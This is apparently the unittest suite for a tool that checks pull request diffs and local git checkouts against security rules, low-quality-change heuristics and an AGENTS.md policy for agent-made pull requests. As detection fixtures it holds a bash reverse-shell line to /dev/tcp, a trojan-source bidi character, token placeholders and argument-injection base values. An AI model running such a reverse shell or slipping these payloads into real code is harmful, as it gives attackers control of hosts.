"""gitbills_preflight: a unified diff or a local checkout through the 14 security rules, the slop heuristics and the
AGENTS.md policy (as the base commit holds it), offline. The handler returns JSON and never raises."""
import json
import os
import tempfile
import unittest
from unittest import mock

from helpers import (AWS_KEY, GIT, GITHUB_TOKEN, PREFLIGHT_COMMAND, RLO, RepoCase, added_diff, checkout, guard, rmtree,
                     tools)

CLEAN = added_diff('src/app.py', ['def add(a, b):', '    return a + b'])


def run(args, session_cwd=None):
    return tools.run('gitbills_preflight', args, session_cwd)


class DiffMode(unittest.TestCase):
    def test_a_clean_diff_is_ready_with_a_two_line_receipt(self):
        out = run({'diff': CLEAN, 'title': 'Add add()', 'body': 'Adds add().'})
        self.assertEqual((out['ok'], out['verdict'], out['risk_grade'], out['findings']), (True, 'ready', 'A', []))
        lines = out['markdown_receipt'].split('\n')
        self.assertEqual(len(lines), 2)
        self.assertTrue(lines[0].startswith('**GitBills preflight:** `ready`, grade `A`'))
        self.assertIn('Checked offline with the GitBills plugin 0.9.0 for Hermes Agent', lines[1])
        self.assertIn('nothing sent', lines[1])
        self.assertEqual(out['protocol'], 'gitbills-preflight/1')
        self.assertEqual(out['rules_checked'], 14)
        self.assertEqual(out['next_step'], 'Ready: paste markdown_receipt into the pull request description.')
        self.assertNotIn('signals', out)

    def test_a_credential_blocks_security_with_grade_and_remediation_never_echoing_it(self):
        out = run({'diff': added_diff('src/settings.py', [f'TOKEN = "{GITHUB_TOKEN}"'])})
        self.assertEqual(out['verdict'], 'blocked_security')
        self.assertFalse(out['ok'])
        self.assertIn(out['risk_grade'], ('C', 'D', 'F'))
        first = out['findings'][0]
        self.assertEqual((first['rule'], first['detail'], first['severity'], first['path'], first['line']),
                         ('secret_leak', 'github_token', 'critical', 'src/settings.py', 1))
        self.assertIn('rotate', first['remediation'])
        self.assertNotIn(GITHUB_TOKEN, json.dumps(out))
        self.assertNotIn(GITHUB_TOKEN[4:24], json.dumps(out))

    def test_trojan_source_and_reverse_shells_block(self):
        out = run({'diff': added_diff('src/auth.js', [f'/* {RLO} */ grant();'])})
        self.assertIn('trojan_source_bidi', [f['rule'] for f in out['findings']])
        out = run({'diff': added_diff('deploy.sh', ['bash -i >& /dev/tcp/10.0.0.1/4242 0>&1'])})
        self.assertEqual(out['verdict'], 'blocked_security')
        self.assertIn('reverse_shell', [f['rule'] for f in out['findings']])

    def test_slop_blocks(self):
        out = run({'diff': added_diff('solution.md', ['# Solution', 'done']), 'title': 'fix: the bug'})
        self.assertEqual(out['verdict'], 'blocked_slop')
        self.assertIn('ai_scratch_or_solution_artifact', out['slop_reasons'])

    def test_the_policy_argument_applies_to_a_diff_in_either_dialect(self):
        diff = added_diff('src/app.py', ['x = 1'])
        for text in ('## Pull requests from agents\n- agents: maintainers_only\n', '## GitBills\n- agents: none\n'):
            out = run({'diff': diff, 'policy': text})
            self.assertEqual(out['verdict'], 'blocked_policy', text)
            self.assertIn('agents_maintainers_only', out['policy']['violations'])
            self.assertEqual(out['policy']['source'], 'policy argument')
        out = run({'diff': diff, 'policy': '## GitBills policy\nrequire_linked_issue: true\n', 'title': 'Add x',
                   'body': 'Adds x.'})
        self.assertIn('issue_link_missing', out['policy']['violations'])
        out = run({'diff': diff, 'policy': '## GitBills policy\nrequire_linked_issue: true\n', 'body': 'Fixes #4'})
        self.assertEqual(out['policy']['violations'], [])

    def test_an_empty_diff_is_empty(self):
        out = run({'diff': ''})
        self.assertEqual((out['verdict'], out['ok']), ('empty_diff', True))
        self.assertIn('empty_diff', out['markdown_receipt'])

    def test_a_receipt_link_needs_a_clean_repo(self):
        out = run({'diff': CLEAN, 'repo': 'Owner/Repo', 'pr_number': 7})
        self.assertEqual(out['receipt_url'], 'https://gitbills.com/owner/repo/pull/7')
        self.assertIn('(https://gitbills.com/owner/repo/pull/7)', out['markdown_receipt'])
        self.assertEqual(run({'diff': CLEAN, 'repo': 'not a repo'})['error']['code'], 'invalid_repo')
        self.assertEqual(run({'diff': CLEAN, 'pr_number': 7})['error']['code'], 'bad_arguments')

    def test_bad_arguments_answer_errors_never_raising(self):
        for args, code in (({'diff': 7}, 'bad_arguments'), ({'diff': CLEAN, 'base': 'origin/main'}, 'bad_arguments'),
                           ({'diff': CLEAN, 'title': ['x']}, 'bad_arguments'),
                           ({'diff': 'x' * (1_048_577)}, 'bad_arguments'),
                           ({'diff': CLEAN, 'pr_number': 0, 'repo': 'o/r'}, 'bad_arguments'),
                           ({'diff': CLEAN, 'title': 'x' * 1001}, 'invalid_field'),
                           ({'diff': '\ud800'}, 'invalid_diff'), ({'policy': 'x', 'cwd': '.'}, 'bad_arguments')):
            with self.subTest(args=str(args)[:60]):
                out = run(args)
                self.assertFalse(out['ok'])
                self.assertEqual(out['error']['code'], code)
                self.assertIn(PREFLIGHT_COMMAND, out['hint'])
        self.assertEqual(run('not an object')['error']['code'], 'bad_arguments')
        tmp = tempfile.mkdtemp(prefix='gbn')
        self.addCleanup(rmtree, tmp)
        with mock.patch.object(tools.os, 'getcwd', return_value=os.path.join(tmp, 'gone')):
            self.assertEqual(run(None)['error']['code'], 'not_a_checkout', 'no arguments: this folder, here none')

    def test_an_unexpected_failure_is_an_internal_error_without_details(self):
        with mock.patch.object(tools, 'evaluate_preflight', side_effect=KeyError('secret detail')):
            out = run({'diff': CLEAN})
        self.assertEqual(out['error'], {'code': 'internal_error', 'message': 'The tool failed: KeyError.'})

    def test_the_handler_returns_json(self):
        handler = tools.make_handlers()['gitbills_preflight']
        out = json.loads(handler({'diff': CLEAN}, task_id='x', session_id='y'))
        self.assertEqual(out['verdict'], 'ready')
        self.assertEqual(out['plugin'], 'gitbills 0.9.0')


@unittest.skipUnless(GIT, 'needs git on PATH')
class CheckoutMode(RepoCase):
    def test_the_committed_change_against_a_base(self):
        self.write('src/app.py', 'def add(a, b):\n    return a + b\n')
        self.write('tests/test_app.py', 'def test_add():\n    assert add(1, 2) == 3\n')
        self.commit('add')
        out = run({'cwd': self.repo, 'base': 'origin/main', 'title': 'Add add()', 'body': 'Adds add().'})
        self.assertEqual((out['verdict'], out['files_changed']), ('ready', 2), out.get('error'))
        self.assertEqual(out['checked']['range'], 'origin/main...HEAD')
        self.assertEqual(out['checked']['base']['name'], 'origin/main')
        self.assertEqual(os.path.normcase(out['checked']['checkout']), os.path.normcase(self.repo))

    def test_without_a_base_the_working_tree_against_the_auto_base(self):
        self.write('src/app.py', f'KEY = "{AWS_KEY}"\n')
        self.git('add', 'src/app.py')
        self.write('loose.txt', 'not added\n')
        out = run({'cwd': self.repo})
        self.assertEqual(out['verdict'], 'blocked_security')
        self.assertEqual(out['checked']['range'], 'origin/HEAD merge base...working tree')
        self.assertIn('1 untracked file(s) are not in the diff', out['checked']['note'])

    def test_the_session_folder_is_the_default_and_subfolders_work(self):
        self.write('src/deep/app.py', 'x = 1\n')
        self.commit('x')
        out = run({'base': 'origin/main'}, session_cwd=lambda: os.path.join(self.repo, 'src', 'deep'))
        self.assertEqual(out['verdict'], 'ready', out.get('error'))
        out = run({'base': 'origin/main', 'cwd': 'src'}, session_cwd=lambda: self.repo)
        self.assertEqual(out['verdict'], 'ready', out.get('error'))

    def test_the_policy_comes_from_the_base_commit_not_the_branch(self):
        self.write('AGENTS.md', '## GitBills\n- Max files changed: 1\n')
        self.commit('policy on main')
        self.git('update-ref', 'refs/remotes/origin/main', self.git('rev-parse', 'HEAD'))
        self.write('AGENTS.md', '## GitBills\n- Max files changed: 100\n')
        self.write('a.py', 'a = 1\n')
        self.write('b.py', 'b = 1\n')
        self.commit('loosen the policy and change three files')
        out = run({'cwd': self.repo, 'base': 'origin/main'})
        self.assertEqual(out['verdict'], 'blocked_policy')
        self.assertEqual(out['policy']['source'], 'origin/main:AGENTS.md')
        self.assertIn('max_files_changed_exceeded', out['policy']['violations'])
        self.assertIn('policy_file_modified', out['policy']['violations'])

    def test_a_github_folder_policy_at_the_base(self):
        self.write('.github/AGENTS.md', '## Agent pull requests\n- agents: closed\n')
        self.commit('policy')
        self.git('update-ref', 'refs/remotes/origin/main', self.git('rev-parse', 'HEAD'))
        self.write('x.py', 'x = 1\n')
        self.commit('x')
        out = run({'cwd': self.repo, 'base': 'origin/main'})
        self.assertEqual(out['policy']['source'], 'origin/main:.github/AGENTS.md')
        self.assertEqual(out['verdict'], 'blocked_policy')

    def link_at_base(self, links, files=None):
        """Commit, as the base, links ({path: target}, written straight into git, no link on disk) and files."""
        for path, content in (files or {}).items():
            self.write(path, content)
            self.git('add', path)
        for path, target in links.items():
            blob = self.git('hash-object', '-w', '--stdin', stdin=target)
            self.git('update-index', '--add', '--cacheinfo', f'120000,{blob},{path}')
        self.git('commit', '-q', '-m', 'links')
        self.git('update-ref', 'refs/remotes/origin/main', self.git('rev-parse', 'HEAD'))
        self.write('x.py', 'x = 1\n')
        self.commit('x')
        return run({'cwd': self.repo, 'base': 'origin/main'})

    def test_a_policy_linked_inside_the_tree_is_read_through_git(self):
        out = self.link_at_base({'AGENTS.md': 'CLAUDE.md'}, {'CLAUDE.md': '## GitBills\n- agents: none\n'})
        self.assertEqual(out['policy']['source'], 'origin/main:AGENTS.md -> CLAUDE.md')
        self.assertEqual(out['verdict'], 'blocked_policy')
        self.assertIn('agents_maintainers_only', out['policy']['violations'])

    def test_a_change_to_the_linked_policy_file_counts_as_a_policy_change(self):
        self.link_at_base({'AGENTS.md': 'docs/agents.md'}, {'docs/agents.md': '## GitBills\n- Max files changed: 9\n'})
        self.write('docs/agents.md', '## GitBills\n- Max files changed: 99\n')
        self.commit('loosen it')
        out = run({'cwd': self.repo, 'base': 'origin/main'})
        self.assertIn('policy_file_modified', out['policy']['violations'])

    def test_links_out_of_the_tree_dangling_or_too_deep_are_refused(self):
        cases = [({'AGENTS.md': 'gone.md'}, None), ({'AGENTS.md': '../outside.md'}, None),
                 ({'AGENTS.md': '/etc/agents.md'}, None),
                 ({'AGENTS.md': 'a', 'a': 'b', 'b': 'c', 'c': 'd', 'd': 'e', 'e': 'f'}, {'f': '## GitBills\n'})]
        for links, files in cases:
            with self.subTest(links=links):
                self.setUp()
                out = self.link_at_base(links, files)
                self.assertEqual(out['error']['code'], 'policy_unreadable')
                self.assertIn('out of the tree, dangling, or too deep', out['error']['message'])

    def test_errors_say_what_to_do(self):
        out = run({'cwd': self.repo, 'base': 'origin/nope'})
        self.assertEqual(out['error']['code'], 'no_base')
        self.assertIn('git fetch origin', out['error']['message'])
        self.git('checkout', '-q', 'main')
        self.assertEqual(run({'cwd': self.repo, 'base': 'origin/main'})['error']['code'], 'base_holds_head')
        for bad in ('--output=x', 'a..b', '-x', 'a b'):
            self.assertEqual(run({'cwd': self.repo, 'base': bad})['error']['code'], 'invalid_base', bad)
        tmp = tempfile.mkdtemp(prefix='gbx')
        self.addCleanup(rmtree, tmp)
        self.assertEqual(run({'cwd': tmp})['error']['code'], 'not_a_checkout')
        self.assertEqual(run({'cwd': os.path.join(tmp, 'missing')})['error']['code'], 'not_a_checkout')

    def test_no_trusted_git_is_an_error_not_a_planted_git(self):
        with mock.patch.dict(os.environ, {'PATH': self.repo}):
            out = run({'cwd': self.repo, 'base': 'origin/main'})
        self.assertEqual(out['error']['code'], 'git_not_found')

    def test_git_runs_with_the_guards_switches_and_never_writes(self):
        self.write('x.py', 'x = 1\n')
        self.commit('x')
        index = os.path.join(self.repo, '.git', 'index')
        before = os.stat(index).st_mtime_ns
        with mock.patch.object(guard.subprocess, 'Popen', wraps=guard.subprocess.Popen) as popen:
            out = run({'cwd': self.repo})
        self.assertEqual(out['verdict'], 'ready', out.get('error'))
        self.assertEqual(os.stat(index).st_mtime_ns, before, 'the index was rewritten')
        self.assertTrue(popen.called)
        for call in popen.call_args_list:
            argv = call.args[0]
            self.assertIn(f'core.hooksPath={guard._NO_HOOKS}', argv)
            self.assertIn('diff.autoRefreshIndex=false', argv)
            self.assertEqual(call.kwargs['env']['GIT_ALLOW_PROTOCOL'], 'none')
            self.assertEqual(call.kwargs['env']['GIT_OPTIONAL_LOCKS'], '0')
            verb = next(a for a in argv[1:] if not a.startswith('-') and '=' not in a)
            self.assertIn(verb, ('config', 'rev-parse', 'merge-base', 'diff', 'ls-files', 'ls-tree', 'cat-file'), argv)

    def test_a_diff_over_a_megabyte_is_refused(self):
        self.write('big.txt', ('y' * 99 + '\n') * 11_000)
        self.commit('big')
        out = run({'cwd': self.repo, 'base': 'origin/main'})
        self.assertEqual(out['error']['code'], 'diff_too_large')


class Collect(unittest.TestCase):
    def test_auto_bases_prefer_upstream(self):
        self.assertEqual(checkout.AUTO_BASES[0], 'upstream/HEAD')
        self.assertEqual(checkout.AUTO_BASES[3], 'origin/HEAD')


if __name__ == '__main__':
    unittest.main()
